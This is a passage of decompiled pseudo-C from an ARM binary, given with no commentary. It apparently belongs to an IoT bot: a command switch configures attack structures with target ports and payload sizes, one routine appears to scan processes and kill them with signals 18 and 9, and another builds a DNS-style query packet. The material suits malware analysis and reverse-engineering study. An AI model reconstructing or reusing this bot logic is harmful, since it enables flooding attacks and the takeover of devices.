      uVar8 = 0xf;
    }
    uVar7 = FUN_0004a5cc(&local_2310,auStack_3418,uVar8);
    *(undefined1 *)((int)&local_2310 + uVar8) = 0;
    iVar4 = FUN_00046d50(2,uVar7,&local_3574);
    if ((iVar4 == 1) && (local_3574 != 0)) {
      FUN_000309cc();
    }
    break;
  case 6:
    break;
  case 7:
    break;
  case 8:
    break;
  case 9:
    break;
  case 10:
    break;
  case 0xb:
    break;
  case 0xc:
    break;
  case 0xd:
    break;
  case 0xe:
    break;
  case 0xf:
    break;
  case 0x10:
    FUN_0001d550(local_3474,*(undefined4 *)(iVar12 + DAT_0001e95c));
    break;
  case 0x11:
    FUN_0001d550(local_3474,*(undefined4 *)(iVar12 + DAT_0001e958));
    break;
  case 0x12:
    FUN_0001d550(local_3474,*(undefined4 *)(iVar12 + DAT_0001e954));
    break;
  case 0x13:
    FUN_0001d550(local_3474,*(undefined4 *)(iVar12 + DAT_0001e950));
    break;
  case 0x14:
    FUN_0001d550(local_3474,*(undefined4 *)(iVar12 + DAT_0001e9a4));
    break;
  case 0x15:
    local_359c = 0;
    local_3598 = 0;
    FUN_0001ca7c(local_3474,&local_2310);
    FUN_0001d258(local_3474,&local_3594,&local_3598,&local_3574,&local_359c);
    iVar15 = local_359c;
    FUN_0004a5cc(local_1094,&local_3574,local_359c << 2);
    iVar4 = DAT_0001e928;
    puVar5 = (undefined4 *)(DAT_0001e928 + 0x1dba8);
    local_3584 = local_3594;
    local_3580 = local_3590;
    local_357c = uStack_358c;
    local_3578 = uStack_3588;
    local_1054 = iVar15;
    uVar2 = (undefined1)local_3598;
    FUN_0004acb0(puVar5,0,DAT_0001e92c);
    *(int *)(iVar4 + 0x1dbd8) = local_3590;
    *(undefined4 *)(iVar4 + 0x1dbc4) = local_230c;
    *(undefined4 *)(iVar4 + 0x1dbc8) = local_2308;
    *(uint *)(iVar4 + 0x1dbc0) = local_2310;
    *(undefined4 *)(iVar4 + 0x1dbcc) = local_1258;
    *(undefined2 *)(iVar4 + 0x1dbd0) = local_2304;
    *(undefined2 *)(iVar4 + 0x1dbd2) = local_22f8;
    *(uint *)(iVar4 + 0x1dbb8) = (uint)local_346a;
    *(undefined2 *)(iVar4 + 0x1dbd4) = local_22fc;
    *(undefined4 *)(iVar4 + 0x1ec70) = local_1260;
    *(undefined1 *)(iVar4 + 0x1dbdc) = uVar2;
    *(undefined4 *)(iVar4 + 0x1ec6c) = local_1264;
    *(int *)(iVar4 + 0x1ed14) = local_11ac;
    *(undefined1 *)(iVar4 + 0x1dbbc) = 1;
    *puVar5 = local_3584;
    *(int *)(iVar4 + 0x1dbac) = local_3580;
    *(undefined4 *)(iVar4 + 0x1dbb0) = local_357c;
    *(undefined4 *)(iVar4 + 0x1dbb4) = local_3578;
    if (0 < local_11ac) {
      FUN_0004a5cc(iVar4 + 0x1ec74,auStack_124c,local_11ac << 2);
      FUN_0004a5cc(iVar4 + 0x1ecf4,auStack_11cc,local_11ac);
    }
    iVar4 = DAT_0001e9a8;
    if (local_125c != 0) {
      FUN_0004a5cc(DAT_0001e9a8 + 0x1e741,auStack_22ec,local_12ec[0]);
      iVar14 = local_1268;
      *(int *)(iVar4 + 0x1f744) = local_12ec[0];
      *(int *)(iVar4 + 0x1f7c8) = local_1268;
      if ((0 < local_1268) &&
         (FUN_0004a5cc(iVar4 + 0x1f748,local_12ec + 1,local_1268 << 2), iVar14 != 1)) {
        uVar7 = FUN_00048e30();
        FUN_00042624(uVar7,local_1268);
        iVar4 = DAT_0001e9ac;
        if (extraout_r1 < 1) {
          iVar15 = 0;
        }
        else {
          piVar10 = local_12ec;
          piVar11 = piVar10 + extraout_r1;
          iVar15 = 0;
          do {
            piVar10 = piVar10 + 1;
            iVar15 = iVar15 + *piVar10;
          } while (piVar11 != piVar10);
        }
        iVar14 = local_12ec[extraout_r1 + 1];
        FUN_0004a5cc(DAT_0001e9ac + 0x1e7d1,auStack_22ec + iVar15,iVar14);
        *(int *)(iVar4 + 0x1f7d4) = iVar14;
        *(int *)(iVar4 + 0x1f7d8) = iVar14;
        *(undefined4 *)(iVar4 + 0x1f858) = 1;
        iVar15 = local_1054;
      }
    }
    iVar4 = DAT_0001e930;
    *(int *)(DAT_0001e930 + 0x1ee44) = iVar15;
    *(undefined4 *)(iVar4 + 0x1ee48) = local_22f0;
    if (0 < iVar15) {
      FUN_0004a5cc(iVar4 + 0x1ee04,local_1094,iVar15 << 2);
    }
    iVar4 = DAT_0001e938;
    iVar15 = DAT_0001e934 + 0x1dccc;
    *(undefined4 *)(DAT_0001e934 + 0x1ed8c) = local_1098;
    FUN_0001d394(iVar15,*(undefined4 *)(iVar12 + iVar4),1);
    break;
  case 0x16:
    FUN_0001ca7c(local_3474,&local_2310);
    if (local_3458 == 0) {
      local_3458 = 1;
    }
    if (local_2418 - 1 < 0xff) {
      local_2300 = local_3458;
      FUN_0004a5cc(&local_3574,auStack_3418);
      *(undefined1 *)((int)&local_3574 + local_2418) = 0;
      if ((local_3574 & 0xff) != 0) {
        local_3580 = 0;
        local_357c = 0;
        local_3578 = 0;
        if (local_346c == 0) {
          local_346c = 0x50;
        }
        local_3584 = 2;
        uVar3 = FUN_00046a70(local_346c);
        local_3584 = CONCAT22(uVar3,(undefined2)local_3584);
        iVar4 = FUN_0001f0d8(&local_3574,&local_3580);
        if (iVar4 != 0) {
          local_3580 = FUN_00046a4c(local_3470);
        }
        iVar4 = DAT_0001e998;
        if (local_3580 != 0) {
          FUN_00030274(DAT_0001e998 + 0x1f7bc,&local_3574,0x100);
          if (local_11a0[0] == '\0') {
            *(undefined2 *)(iVar4 + 0x1f8bc) = 0x2f;
          }
          else {
            FUN_00030274(iVar4 + 0x1f8bc,local_11a0,0x100);
          }
          iVar4 = DAT_0001e99c;
          puVar5 = (undefined4 *)(DAT_0001e99c + 0x1e644);
          *(uint *)(DAT_0001e99c + 0x1e654) = (uint)local_346a;
          *(char *)(iVar4 + 0x1e666) = (char)local_2300;
          *(undefined1 *)(iVar4 + 0x1e658) = 1;
          if (local_10a0 < 1) {
            local_10a0 = 0x100;
          }
          *(int *)(iVar4 + 0x1f9f8) = local_10a0;
          *(undefined4 *)(iVar4 + 0x1f9f0) = local_11a8;
          *(undefined4 *)(iVar4 + 0x1fa00) = local_109c;
          *(undefined4 *)(iVar4 + 0x1f6f8) = local_1098;
          *(undefined4 *)(iVar4 + 0x1fa0c) = local_1048;
          *(undefined4 *)(iVar4 + 0x1fa10) = local_1044;
          *(undefined4 *)(iVar4 + 0x1fa08) = local_104c;
          *(undefined4 *)(iVar4 + 0x1f9f4) = local_11a4;
          *(undefined4 *)(iVar4 + 0x1f744) = local_1264;
          iVar15 = DAT_0001e9a0;
          *puVar5 = local_3584;
          *(int *)(iVar4 + 0x1e648) = local_3580;
          *(undefined4 *)(iVar4 + 0x1e64c) = local_357c;
          *(undefined4 *)(iVar4 + 0x1e650) = local_3578;
          *(undefined4 *)(iVar4 + 0x1f748) = local_1260;
          FUN_0001d394(puVar5,*(undefined4 *)(iVar12 + iVar15),0);
        }
      }
    }
    break;
  case 0x17:
    FUN_0001ca7c(local_3474,&local_2310);
    if (0 < local_3444) {
      local_103c = local_3444;
    }
    if (0 < local_3448) {
      local_1038 = local_3448;
    }
    local_1054 = local_34;
    if (local_34 < 1) {
      local_34 = 0;
      local_1034[0] = 0;
      local_1054 = 1;
    }
    local_1094[0] = FUN_00046a4c(local_3470);
    local_357c = 0;
    local_3578 = 0;
    local_3584 = CONCAT22(local_3584._2_2_,2);
    uVar3 = FUN_00046a70(local_346c);
    local_3584 = CONCAT22(uVar3,(undefined2)local_3584);
    iVar15 = FUN_00046a4c(local_3470);
    iVar4 = DAT_0001e984;
    puVar13 = (uint *)(DAT_0001e984 + 0x1e3a8);
    local_3574 = local_3584;
    uStack_356c = local_357c;
    uStack_3568 = local_3578;
    local_3580 = iVar15;
    iStack_3570 = iVar15;
    FUN_0004acb0(puVar13,0,DAT_0001e988);
    *(undefined2 *)(iVar4 + 0x1e3be) = (undefined2)local_2310;
    *(undefined2 *)(iVar4 + 0x1e3c0) = (undefined2)local_230c;
    *(undefined2 *)(iVar4 + 0x1e3c2) = (undefined2)local_2308;
    *(undefined4 *)(iVar4 + 0x1e3c4) = local_1258;
    *(undefined2 *)(iVar4 + 0x1e3c8) = local_2304;
    *(uint *)(iVar4 + 0x1e3b8) = (uint)local_346a;
    *(undefined1 *)(iVar4 + 0x1e3ca) = (undefined1)local_2300;
    *(undefined4 *)(iVar4 + 0x1f4ac) = local_1260;
    *(undefined4 *)(iVar4 + 0x1f4a8) = local_1264;
    *(int *)(iVar4 + 0x1f550) = local_11ac;
    *(undefined1 *)(iVar4 + 0x1e3bc) = 1;
    *(int *)(iVar4 + 0x1e3cc) = iVar15;
    *puVar13 = local_3574;
    *(int *)(iVar4 + 0x1e3ac) = iStack_3570;
    *(undefined4 *)(iVar4 + 0x1e3b0) = uStack_356c;
    *(undefined4 *)(iVar4 + 0x1e3b4) = uStack_3568;
    if (0 < local_11ac) {
      FUN_0004a5cc(iVar4 + 0x1f4b0,auStack_124c,local_11ac << 2);
      FUN_0004a5cc(iVar4 + 0x1f530,auStack_11cc,local_11ac);
    }
    iVar4 = DAT_0001e9b0;
    if (local_125c != 0) {
      FUN_0004a5cc(DAT_0001e9b0 + 0x1e801,auStack_22ec,local_12ec[0]);
      iVar15 = local_1268;
      *(int *)(iVar4 + 0x1f804) = local_12ec[0];
      *(int *)(iVar4 + 0x1f888) = local_1268;
      if ((0 < local_1268) &&
         (FUN_0004a5cc(iVar4 + 0x1f808,local_12ec + 1,local_1268 << 2), iVar15 != 1)) {
        uVar7 = FUN_00048e30();
        FUN_00042624(uVar7,local_1268);
        iVar4 = DAT_0001e9b4;
        if (extraout_r1_00 < 1) {
          iVar15 = 0;
        }
        else {
          piVar11 = local_12ec;
          piVar10 = piVar11 + extraout_r1_00;
          iVar15 = 0;
          do {
            piVar11 = piVar11 + 1;
            iVar15 = iVar15 + *piVar11;
          } while (piVar11 != piVar10);
        }
        iVar14 = local_12ec[extraout_r1_00 + 1];
        FUN_0004a5cc(DAT_0001e9b4 + 0x1e891,auStack_22ec + iVar15,iVar14);
        *(int *)(iVar4 + 0x1f894) = iVar14;
        *(int *)(iVar4 + 0x1f898) = iVar14;
        *(undefined4 *)((int)&DAT_0001f918 + iVar4) = 1;
      }
    }
    iVar4 = DAT_0001e98c;
    *(undefined4 *)(DAT_0001e98c + 0x1f83c) = local_1048;
    *(undefined4 *)(iVar4 + 0x1f840) = local_1044;
    *(undefined4 *)(iVar4 + 0x1f844) = local_1040;
    if (local_10a0 < 1) {
      local_10a0 = 0x100;
    }
    *(undefined4 *)(iVar4 + 0x1f838) = local_104c;
    *(int *)(iVar4 + 0x1f828) = local_10a0;
    *(undefined4 *)(iVar4 + 0x1f824) = local_11a4;
    *(undefined4 *)(iVar4 + 0x1f830) = local_109c;
    *(undefined4 *)(iVar4 + 0x1f820) = local_11a8;
    *(undefined4 *)(iVar4 + 0x1f528) = local_1098;
    *(int *)(iVar4 + 0x1f56c) = local_1054;
    *(undefined4 *)(iVar4 + 0x1f570) = local_22f0;
    *(undefined2 *)(iVar4 + 0x1f834) = local_1050;
    if (0 < local_1054) {
      FUN_0004a5cc(iVar4 + 0x1f52c,local_1094,local_1054 << 2);
    }
    iVar4 = DAT_0001e990;
    iVar15 = DAT_0001e990 + 0x1e50c;
    *(int *)(DAT_0001e990 + 0x1f8e4) = local_1038;
    *(int *)(iVar4 + 0x1f8e0) = local_103c;
    FUN_0004a5cc(iVar4 + 0x1f8e8,local_1034,0x1000);
    FUN_0001d394(iVar15,*(undefined4 *)(iVar12 + DAT_0001e994),0);
    break;
  case 0x18:
    if (local_3470 != 0) {
      local_3574 = FUN_00046a4c();
      iVar4 = FUN_00046adc(2,&local_3574,&local_2310,0x10);
      if (iVar4 != 0) {
        if (local_3438 == 0) {
          local_3438 = 0x1e;
        }
        FUN_0002a5e4(local_346c,&local_2310,local_346a,local_3438);
      }
    }
    break;
  case 0x19:
    if (0 < (int)local_2418) {
      uVar8 = local_2418;
      if ((int)DAT_0001e948 <= (int)local_2418) {
        uVar8 = DAT_0001e948;
      }
      puVar5 = (undefined4 *)thunk_FUN_000459e4(0xc);
      if (puVar5 != (undefined4 *)0x0) {
        iVar4 = thunk_FUN_000459e4(uVar8 + 1);
        puVar5[2] = iVar4;
        if (iVar4 == 0) {
          thunk_FUN_00044ac8(puVar5);
          return;
        }
        FUN_0004a5cc(iVar4,auStack_3418,uVar8);
        *puVar5 = param_3;
        puVar5[1] = param_4;
        *(undefined1 *)(iVar4 + uVar8) = 0;
        FUN_0004bafc(&local_2310);
        FUN_0004bb48(&local_2310,0x20000);
        iVar4 = FUN_0004c0b8(&local_3574,&local_2310,DAT_0001e94c + 0x1e038,puVar5);
        if (iVar4 == 0) {
          FUN_0004baf4(&local_2310);
          FUN_0004c668(local_3574);
        }
        else {
          thunk_FUN_00044ac8(puVar5[2]);
          thunk_FUN_00044ac8(puVar5);
          FUN_0004baf4(&local_2310);
        }
      }
    }
    break;
  case 0x1a:
    if (0 < (int)local_2418) {
      uVar8 = local_2418;
      if ((int)DAT_0001e944 <= (int)local_2418) {
        uVar8 = DAT_0001e944;
      }
      FUN_0004a5cc(&local_2310,auStack_3418,uVar8);
      *(undefined1 *)((int)&local_2310 + uVar8) = 0;
      FUN_00030b04();
    }
    break;
  case 0x1b:
    break;
  case 0x1c:
    break;
  case 0x1d:
    if (local_3470 != 0) {
      local_3584 = FUN_00046a4c();
      iVar4 = FUN_00046adc(2,&local_3584,&local_3574,0x10);
      if (iVar4 != 0) {
        if ((int)local_2418 < 0) {
          uVar8 = 0;
        }
        else {
          uVar8 = local_2418;
          if ((int)DAT_0001e940 <= (int)local_2418) {
            uVar8 = DAT_0001e940;
          }
        }
        FUN_0004a5cc(&local_2310,auStack_3418,uVar8);
        *(undefined1 *)((int)&local_2310 + uVar8) = 0;
        FUN_0002a6b8(local_346c,&local_3574,local_346a);
      }
    }
    break;
  case 0x1e:
    FUN_0002a7b0();
    break;
  case 0x1f:
    iVar4 = FUN_00043700(0x54);
    if (0 < iVar4) {
      uVar17 = FUN_0003622c();
      uVar8 = (int)((ulonglong)uVar17 >> 0x20) - (uint)((int)uVar17 == 0);
      bVar16 = 0x18fffffe < (int)uVar17 - 1U;
      if (uVar8 != 0 || uVar8 < bVar16) {
        uVar9 = (uint)local_346a;
        lVar1 = CONCAT44(uVar9 - 1,uVar8 - !bVar16);
        if (99 < uVar9 - 1) {
          uVar9 = 0x32;
        }
        iVar4 = iVar4 * uVar9;
        if (iVar4 < 100) {
          iVar4 = 1;
        }
        else {
          lVar1 = (longlong)iVar4 * (longlong)DAT_0001e93c;
          iVar4 = (int)(lVar1 >> 0x25) - (iVar4 >> 0x1f);
          if (0x3f < iVar4) {
            iVar4 = 0x40;
          }
        }
        if (((0 < local_3438) && (local_3470 != 0)) && (local_346c != 0)) {
          local_3594 = FUN_00046a4c(local_3470,(int)lVar1);
          iVar12 = FUN_00046adc(2,&local_3594,&local_3584,0x10);
          if (iVar12 != 0) {
            uVar8 = local_2418 & ~((int)local_2418 >> 0x1f);
            if (0x7e < (int)uVar8) {
              uVar8 = 0x7f;
            }
            FUN_0004a5cc(&local_2310,auStack_3418,uVar8);
            puVar13 = (uint *)((int)auStack_2030 + uVar8);
            *(undefined1 *)((int)&local_2310 + uVar8) = 0;
            if ((char)local_2310 != '\0') {
              if (local_2314 < 2) {
                puVar13 = &local_3574;
              }
              local_3574 = CONCAT22(local_3574._2_2_,0x78);
              if (1 < local_2314) {
                puVar13 = &local_3574;
                iVar12 = 0;
                do {
                  uVar8 = (uint)(byte)local_2414[iVar12 + 1];
                  iVar15 = iVar12 + uVar8 + 2;
                  if (local_2314 < iVar15) break;
                  if (uVar8 != 0 && local_2414[iVar12] == '\x05') {
                    if (0x3e < uVar8) {
                      uVar8 = 0x3f;
                    }
                    FUN_0004a5cc(puVar13,local_2414 + iVar12 + 2,uVar8);
                    *(undefined1 *)((int)&local_3574 + uVar8) = 0;
                  }
                  iVar12 = iVar15;
                } while (iVar15 + 2 <= local_2314);
              }
              FUN_000311b8(&local_3584,local_346c,&local_2310,puVar13,iVar4,local_3438);
            }
          }
        }
      }
    }
    break;
  case 0x20:
    break;
  case 0x21:
    FUN_00031428();
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001e9b8 @ 0001e9b8
// ---------------------------------------------------------

void FUN_0001e9b8(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  byte *pbVar3;
  uint uVar4;
  undefined1 auStack_250 [64];
  undefined1 auStack_210 [516];
  
  FUN_0004a214(auStack_250,0x40,DAT_0001eab4 + 0x1e9d4,param_1);
  iVar1 = FUN_00049ea4(auStack_250,DAT_0001eab8 + 0x1e9ec);
  if (iVar1 != 0) {
    iVar2 = FUN_00049d3c(auStack_210,0x200,iVar1);
    if (iVar2 == 0) {
      FUN_00049b0c(iVar1);
    }
    else {
      FUN_00049b0c(iVar1);
      iVar1 = FUN_0004b150(auStack_210,0x29);
      if (iVar1 != 0) {
        uVar4 = (uint)*(byte *)(iVar1 + 1);
        iVar2 = 0x13;
        pbVar3 = (byte *)(iVar1 + 1);
        do {
          while (uVar4 == 0x20) {
            pbVar3 = pbVar3 + 1;
            uVar4 = (uint)*pbVar3;
          }
          if ((uVar4 & 0xdf) != 0) {
            do {
              pbVar3 = pbVar3 + 1;
              uVar4 = (uint)*pbVar3;
            } while ((*pbVar3 & 0xdf) != 0);
          }
          if (uVar4 == 0) {
            return;
          }
          iVar2 = iVar2 + -1;
        } while (iVar2 != 0);
        while (uVar4 == 0x20) {
          pbVar3 = pbVar3 + 1;
          uVar4 = (uint)*pbVar3;
        }
        if (uVar4 - 0x30 < 10) {
          FUN_0004a594(pbVar3,0,10);
          return;
        }
      }
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001eabc @ 0001eabc
// ---------------------------------------------------------

void FUN_0001eabc(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  undefined1 *puVar6;
  int iVar7;
  int iVar8;
  undefined8 uVar9;
  undefined1 auStack_160 [64];
  undefined1 auStack_120 [256];
  
  uVar9 = FUN_00043918(DAT_0001ebe0 + 0x1eacc);
  uVar5 = (undefined4)((ulonglong)uVar9 >> 0x20);
  iVar1 = (int)uVar9;
  if (iVar1 != 0) {
    iVar7 = DAT_0001ebe4 + 0x1eae8;
    iVar8 = DAT_0001ebe8 + 0x1eaec;
LAB_0001eaec:
    iVar2 = FUN_00043960(iVar1,uVar5);
    if (iVar2 != 0) {
      while( true ) {
        iVar3 = FUN_00030208(*(undefined1 *)(iVar2 + 0x13));
        uVar5 = 0x100;
        if (iVar3 == 0) break;
        FUN_0004a214(auStack_120,0x100,iVar7,iVar2 + 0x13);
        uVar9 = FUN_00043e78(auStack_120,0);
        uVar5 = (undefined4)((ulonglong)uVar9 >> 0x20);
        iVar2 = (int)uVar9;
        if (iVar2 == -1) break;
        iVar3 = FUN_0004d998(iVar2,auStack_160,0x3f);
        if (0 < iVar3) {
          auStack_160[iVar3] = 0;
          iVar3 = FUN_0004af2c(auStack_160,iVar8);
          auStack_160[iVar3] = 0;
          if (iVar3 != 0) {
            puVar6 = auStack_160 + iVar3;
            do {
              puVar6 = puVar6 + -1;
              iVar4 = FUN_0003021c(*puVar6);
              iVar3 = iVar3 + -1;
              if (iVar4 == 0) break;
              *puVar6 = 0;
            } while (iVar3 != 0);
          }
        }
        FUN_0004d814(iVar2);
        iVar2 = FUN_00043960(iVar1);
        if (iVar2 == 0) goto LAB_0001eb70;
      }
      goto LAB_0001eaec;
    }
LAB_0001eb70:
    FUN_000438f4(iVar1);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001ebec @ 0001ebec
// ---------------------------------------------------------

void FUN_0001ebec(undefined4 param_1,undefined4 *param_2)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  int extraout_r3;
  undefined4 *puVar6;
  undefined4 *puVar7;
  int *piVar8;
  int *piVar9;
  int unaff_r7;
  undefined1 *unaff_r8;
  int unaff_r9;
  undefined1 *unaff_r11;
  bool bVar10;
  undefined8 unaff_d8;
  longlong lVar11;
  undefined8 uVar12;
  int local_1ab4;
  int local_1ab0;
  uint *local_1aa8;
  int *local_1aa4;
  undefined1 local_1aa0 [64];
  undefined1 local_1a60 [152];
  undefined1 local_19c8 [152];
  undefined1 auStack_1930 [256];
  undefined1 auStack_1830 [512];
  undefined4 auStack_1630 [128];
  int aiStack_1430 [256];
  undefined1 auStack_1030 [4100];
  
  piVar8 = (int *)(DAT_0001f09c + 0x1ec10);
  puVar6 = (undefined4 *)(DAT_0001f098 + 0x1ec0c);
  do {
    iVar1 = FUN_00043e78(piVar8,0x42,0x180);
    if ((-1 < iVar1) || (iVar1 = FUN_00043e78(piVar8,0), -1 < iVar1)) {
      iVar2 = FUN_00044020(iVar1,6);
      puVar7 = puVar6;
      if (iVar2 != 0) {
        FUN_0004d814(iVar1);
        iVar2 = FUN_000107e0(0);
        goto LAB_0001ed20;
      }
      break;
    }
    puVar7 = puVar6 + 1;
    piVar8 = (int *)*puVar6;
    puVar6 = puVar7;
  } while (piVar8 != (int *)0x0);
  FUN_0001eabc();
  FUN_0004d7e4(0);
  FUN_00048e10();
  unaff_r8 = auStack_1030;
  iVar2 = FUN_0004d9cc(DAT_0001f0a0 + 0x1ec64,unaff_r8,DAT_0001f0a4);
  if (0 < iVar2) {
LAB_0001ed20:
    iVar4 = DAT_0001f0ac + 0x1ed2c;
    unaff_d8 = CONCAT44(iVar4,(int)unaff_d8);
    unaff_r8[iVar2] = 0;
    iVar2 = FUN_00043918(iVar4);
    if (iVar2 != 0) {
      local_1ab4 = FUN_0004d8b4();
      local_1ab0 = 5;
      unaff_d8 = CONCAT44(iVar4,DAT_0001f0b0 + 0x1ed60);
      local_1aa4 = (int *)(DAT_0001f0b4 + 0x1ed6c);
      goto LAB_0001ed70;
    }
  }
LAB_0001ec70:
  FUN_0001eabc();
  iVar2 = FUN_00048f40();
  if (-1 < iVar2) {
    if (iVar2 == 0) {
      iVar2 = FUN_0004da24();
      if (iVar2 < 0) goto LAB_0001f064;
      iVar1 = FUN_00048f40();
      if (iVar1 < 0) goto LAB_0001f064;
      if (iVar1 == 0) {
        puVar7 = (undefined4 *)*param_2;
        if ((puVar7 == (undefined4 *)0x0) || (uVar3 = FUN_0004b000(puVar7), uVar3 < 0xc))
        goto LAB_0001ecc0;
        goto LAB_0001f06c;
      }
    }
    FUN_000107e0(0);
    iVar2 = extraout_r3;
LAB_0001ef6c:
    unaff_r8[iVar2 + -0xa70] = (char)puVar7;
    FUN_00030240(unaff_r11);
    iVar2 = FUN_0004aee4(unaff_r11,DAT_0001f0c8 + 0x1ef8c);
    if ((iVar2 != 0) && (iVar2 = FUN_0004b098(unaff_r11,DAT_0001f0cc + 0x1efa4,9), iVar2 != 0)) {
      if (unaff_r8[-0xa70] != '.') goto LAB_0001ee34;
      if (unaff_r8[-0xa6f] == '\0') goto LAB_0001ee34;
      uVar3 = FUN_0004b000(unaff_r11);
      if (0x1f < uVar3) goto LAB_0001ee34;
    }
    if (unaff_r7 < 0x100) goto LAB_0001eea0;
LAB_0001ed90:
    do {
      iVar1 = FUN_00043960(piVar8);
      while (iVar1 != 0) {
        puVar7 = (undefined4 *)(*(byte *)(iVar1 + 0x12) & 0xfb);
        if (((*(byte *)(iVar1 + 0x12) & 0xfb) != 0) ||
           (iVar2 = FUN_00030208(*(undefined1 *)(iVar1 + 0x13)), iVar2 == 0)) goto LAB_0001ed90;
        iVar1 = iVar1 + 0x13;
        unaff_r9 = FUN_0004a484(iVar1);
        if (local_1ab4 == unaff_r9) goto LAB_0001ed90;
        unaff_r8[-0xa70] = (char)puVar7;
        FUN_0004a214(auStack_1930,0x100,(int)unaff_d8,iVar1);
        iVar4 = FUN_00043e78(auStack_1930,puVar7);
        if (iVar4 != -1) {
          unaff_r11 = local_1aa0;
          iVar2 = FUN_0004d998(iVar4,unaff_r11,0x3f);
          FUN_0004d814(iVar4);
          if (0 < iVar2) goto LAB_0001ef6c;
        }
LAB_0001ee34:
        puVar7 = auStack_1630;
        FUN_0004a214(auStack_1830,0x200,DAT_0001f0bc + 0x1ee48,iVar1);
        iVar1 = FUN_0004d9cc(auStack_1830,puVar7,DAT_0001f0c0);
        if (iVar1 < 1) goto LAB_0001ed90;
        unaff_r8[iVar1 + -0x600] = 0;
        iVar1 = FUN_0004aee4(puVar7,unaff_r8);
        puVar7 = (undefined4 *)(uint)(unaff_r7 < 0x100);
        if (iVar1 != 0) {
          iVar1 = FUN_0004986c(auStack_1830,local_1a60);
          if (((iVar1 != 0) || (iVar1 = FUN_0004986c(DAT_0001f0d0 + 0x1f01c,local_19c8), iVar1 != 0)
              ) || (*(int *)(unaff_r8 + -0xa2c) != *(int *)(unaff_r8 + -0x994) ||
                    *(int *)(unaff_r8 + -0xa30) != *(int *)(unaff_r8 + -0x998))) goto LAB_0001ed90;
          if (*(int *)(unaff_r8 + -0x9cc) != *(int *)(unaff_r8 + -0x934) ||
              *(int *)(unaff_r8 + -0x9d0) != *(int *)(unaff_r8 + -0x938)) {
            puVar7 = (undefined4 *)0x0;
          }
        }
        if (puVar7 == (undefined4 *)0x0) goto LAB_0001ed90;
LAB_0001eea0:
        if (*local_1aa4 == 0 && local_1aa4[1] == 0) {
          uVar12 = FUN_0001e9b8(local_1ab4);
          *(undefined8 *)local_1aa4 = uVar12;
        }
        lVar11 = FUN_0001e9b8(unaff_r9);
        uVar3 = (uint)((ulonglong)lVar11 >> 0x20);
        if (lVar11 == 0) goto LAB_0001ed90;
        bVar10 = *local_1aa8 <= (uint)lVar11;
        uVar5 = local_1aa8[1];
        if (uVar3 <= uVar5 && (uint)bVar10 <= uVar3 - uVar5) {
          *(int *)(unaff_r8 + unaff_r7 * 4 + -0x400) = unaff_r9;
          unaff_r7 = unaff_r7 + 1;
        }
        iVar1 = FUN_00043960(piVar8,uVar3 - (uVar5 + !bVar10));
      }
      FUN_000438f4(piVar8);
      iVar1 = 0;
      if (unaff_r7 == 0) goto LAB_0001ec70;
      iVar1 = 0;
      piVar9 = aiStack_1430;
      do {
        piVar8 = piVar9 + 1;
        puVar7 = (undefined4 *)*piVar9;
        FUN_00049304(puVar7,0x12);
        iVar1 = iVar1 + 1;
        FUN_00049304(puVar7,9);
        piVar9 = piVar8;
      } while (iVar1 != unaff_r7);
      *(undefined4 *)(unaff_r8 + -0x990) = DAT_0001f0c4;
      *(undefined4 *)(unaff_r8 + -0x998) = 0;
      *(undefined4 *)(unaff_r8 + -0x994) = 0;
      *(undefined4 *)(unaff_r8 + -0x98c) = 0;
      FUN_0004d7c0(local_19c8);
      local_1ab0 = local_1ab0 + -1;
      if (local_1ab0 == 0) goto LAB_0001ec70;
LAB_0001ed70:
      piVar8 = (int *)FUN_00043918((int)((ulonglong)unaff_d8 >> 0x20));
      if (piVar8 == (int *)0x0) goto LAB_0001ec70;
      unaff_r7 = 0;
      local_1aa8 = (uint *)(DAT_0001f0b8 + 0x1ed90);
    } while( true );
  }
LAB_0001f064:
  uVar3 = FUN_000107e0(1);
LAB_0001f06c:
  FUN_0004acb0(puVar7,iVar1,uVar3);
  FUN_0004a5cc(*param_2,DAT_0001f0d4 + 0x1f090,0xd);
LAB_0001ecc0:
  FUN_0004404c(0xf,DAT_0001f0a8 + 0x1ecd0,0,0,0);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001f0d8 @ 0001f0d8
// ---------------------------------------------------------

undefined4 FUN_0001f0d8(char *param_1,int param_2)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  byte *pbVar6;
  uint uVar7;
  uint uVar8;
  int *piVar9;
  undefined4 uVar10;
  int iVar11;
  undefined4 *puVar12;
  undefined1 *puVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  undefined4 *puVar17;
  undefined1 local_14f8;
  int local_14f4;
  undefined1 auStack_14dc [4];
  undefined8 uStack_14d8;
  undefined8 local_14d0;
  undefined2 local_14c4;
  undefined2 uStack_14c2;
  undefined4 local_14c0;
  undefined4 local_14bc;
  undefined4 local_14b8;
  uint auStack_14b4 [32];
  undefined2 local_1434;
  undefined1 local_1432;
  undefined1 local_142f;
  undefined1 local_1234;
  undefined1 local_1233;
  undefined1 auStack_1232 [514];
  byte local_1030 [8];
  ushort local_1028;
  byte abStack_1026 [4090];
  
  iVar2 = FUN_00046d50(2,param_1,auStack_14dc);
  if (iVar2 == 1) {
    if (param_2 == 0) {
      return 0;
    }
    FUN_0004a5cc(param_2,auStack_14dc,4);
    return 0;
  }
  FUN_0004acb0(&local_1434,0,0x200);
  local_1432 = 1;
  local_142f = 1;
  iVar2 = 0xc;
  local_1434 = (undefined2)DAT_0001f768;
  if (*param_1 == '\0') {
    iVar2 = 0xc;
    iVar15 = 0x10;
    iVar11 = 0xf;
    iVar3 = 0xe;
    iVar16 = 0xd;
    local_14f4 = 0x11;
    local_14f8 = 0;
  }
  else {
    iVar16 = 0xd;
    do {
      while( true ) {
        iVar3 = FUN_0004adec(param_1,0x2e);
        iVar15 = (int)&local_1434 + iVar16;
        puVar13 = (undefined1 *)((int)&local_1434 + iVar2);
        iVar11 = iVar3 - (int)param_1;
        if (iVar3 == 0) {
          iVar3 = FUN_0004b000(param_1);
          if (iVar3 - 1U < 0x3f) {
            iVar2 = iVar3 + iVar16;
            *puVar13 = (char)iVar3;
            FUN_0004a5cc(iVar15,param_1,iVar3);
            local_14f4 = iVar2 + 5;
